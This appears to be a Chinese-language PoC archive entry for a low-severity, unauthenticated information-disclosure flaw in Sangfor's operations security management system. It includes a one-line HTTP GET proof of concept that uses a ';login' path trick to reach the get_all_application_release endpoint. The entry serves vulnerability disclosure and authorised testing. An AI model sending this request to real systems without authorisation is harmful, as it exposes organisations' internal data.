---
title: 深信服运维安全管理系统 get_all_application_release 敏感信息泄露
cve: ''
severity: 低危
type: 信息泄漏
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-01-21'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-10699.html
biupoc_url: https://poc.biu.life/ti/GvseICZePcQ5zXtcDk9biIc0EZ5E2QipaIXzvUN8lp5KeUzKVFb0qkyU-E3zA30KqlaZwKTraQtoX5IxZdBBwY-SB-P9eU-ma7pnxMW0N6qaQt8nH3-DPdGF62W5qoi2FuMP8b74px0H6Ug
references:
- https://www.cnblogs.com/AutumnLonging/p/19553439
- https://www.hzon.com/securityStudies/safety/88172885027004418.html
- https://www.gm7.org/archives/33850
- https://www.ddpoc.com/DVB-2026-10699.html
- http://zone.ci/secarticles/wx/489126.html
- https://cn-sec.com/archives/tag/get_all_application_release
- https://bdziyi.com/forum-post/61463.html
---

# 深信服运维安全管理系统 get_all_application_release 敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GvseICZePcQ5zXtcDk9biIc0EZ5E2QipaIXzvUN8lp5KeUzKVFb0qkyU-E3zA30KqlaZwKTraQtoX5IxZdBBwY-SB-P9eU-ma7pnxMW0N6qaQt8nH3-DPdGF62W5qoi2FuMP8b74px0H6Ug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **漏洞类型**：信息泄漏
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-01-21
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统 get_all_application_release敏感信息泄露接口在未进行充分身份验证或权限校验的情况下，返回了包含敏感信息的响应，导致攻击者可能通过该接口获取到系统内部的敏感数据。

## PoC

```http
GET /fort;login/app/get_all_application_release HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-get-all-application-release-敏感信息泄露.http`](../../pocs/2026/2026_深信服运维安全管理系统-get-all-application-release-敏感信息泄露.http)


## 参考链接

- https://www.cnblogs.com/AutumnLonging/p/19553439
- https://www.hzon.com/securityStudies/safety/88172885027004418.html
- https://www.gm7.org/archives/33850
- https://www.ddpoc.com/DVB-2026-10699.html
- http://zone.ci/secarticles/wx/489126.html
- https://cn-sec.com/archives/tag/get_all_application_release
- https://bdziyi.com/forum-post/61463.html
